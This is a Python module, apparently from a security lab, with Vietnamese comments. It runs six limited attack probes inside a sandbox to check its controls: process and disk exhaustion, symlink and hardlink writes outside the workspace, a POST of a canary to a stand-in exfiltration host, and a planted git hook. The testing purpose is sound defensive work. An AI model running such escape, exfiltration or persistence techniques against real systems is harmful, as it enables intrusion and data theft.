"""Sáu probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
HARDLINK_SEED = b"D24_HARDLINK_DECOY\n"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        # Chỉ lỗi quyền/read-only mới là lớp phòng thủ. EXDEV (link chéo thiết bị), ENOENT... là probe hỏng
        # chứ không phải phòng thủ chặn -> không được tính blocked (xem evidence/verify-blocked.txt).
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            return "blocked"
        return f"error: {errno.errorcode.get(e.errno, e.errno)} {e.strerror}"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """Ghi qua hard link đã tạo trước sandbox, vào file decoy bị denyWrite."""
    target = os.path.join(WORKSPACE, "decoy.txt")
    alias = os.path.join(WORKSPACE, "pre_link")
    try:
        target_stat = os.stat(target)
        alias_stat = os.stat(alias)
        if (target_stat.st_dev, target_stat.st_ino) != (alias_stat.st_dev, alias_stat.st_ino):
            return "error: hard-link fixture paths refer to different files"
        if target_stat.st_nlink < 2:
            return "error: hard-link fixture is not prelinked"
        with open(target, "rb") as f:
            content = f.read(65)
        if not content.startswith(HARDLINK_SEED) or len(content) > 64:
            return "error: hard-link fixture content mismatch"
    except OSError as e:
        return f"error: fixture validation failed ({errno.errorcode.get(e.errno, e.errno)} {e.strerror})"

    try:
        with open(alias, "ab") as f:
            f.write(b"x")
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            return "blocked"
        return f"error: {errno.errorcode.get(e.errno, e.errno)} {e.strerror}"


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    import socket
    import urllib.error
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except urllib.error.HTTPError as e:                  # proxy allowlist trả 403
        return "blocked" if e.code == 403 else f"error: HTTP {e.code}"
    except urllib.error.URLError as e:                   # --network none: không phân giải được / không có route
        r = e.reason
        if isinstance(r, socket.gaierror) or getattr(r, "errno", None) == errno.ENETUNREACH:
            return "blocked"
        return f"error: {r!r}"
    except OSError as e:
        return f"error: {e!r}"


def git_hook_probe() -> str:
    """Probe thứ 6: cài hook vào .git/hooks để mã chạy lại ở lần commit sau (persistence).

    Có giới hạn: chỉ tạo một repo giả trong WORKSPACE (không đụng .git thật), file hook 1 dòng
    'exit 0' vô hại, luôn dọn lại. Phép ghi "đối chứng" vào cùng repo giả nhưng ngoài .git/hooks phải
    thành công trước; nếu đối chứng cũng lỗi thì đó là môi trường hỏng/không ghi được, KHÔNG phải
    lớp phòng thủ chặn riêng .git/hooks -> trả về 'error: ...' (tính là lọt trong asr.py).
    Chỉ tính 'blocked' khi gặp EACCES/EPERM/EROFS lúc ghi vào .git/hooks sau khi đối chứng đã ghi được.
    """
    import shutil
    repo = os.path.join(WORKSPACE, ".d24_hook_repo")
    ctl = os.path.join(repo, "control.txt")
    hooks = os.path.join(repo, ".git", "hooks")
    hook = os.path.join(hooks, "pre-commit")
    try:
        try:
            os.makedirs(repo, exist_ok=True)
            with open(ctl, "w") as f:                    # đối chứng: ghi cạnh .git phải được
                f.write("ok")
        except OSError as e:
            return f"error: đối chứng ghi vào workspace thất bại ({errno.errorcode.get(e.errno, e.errno)}), không kết luận được"
        try:
            os.makedirs(hooks, exist_ok=True)
            with open(hook, "w") as f:
                f.write("#!/bin/sh\nexit 0\n")
            os.chmod(hook, 0o755)
            return "LEAKED"
        except OSError as e:
            if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
                return "blocked"
            return f"error: {e}"
    finally:
        shutil.rmtree(repo, ignore_errors=True)
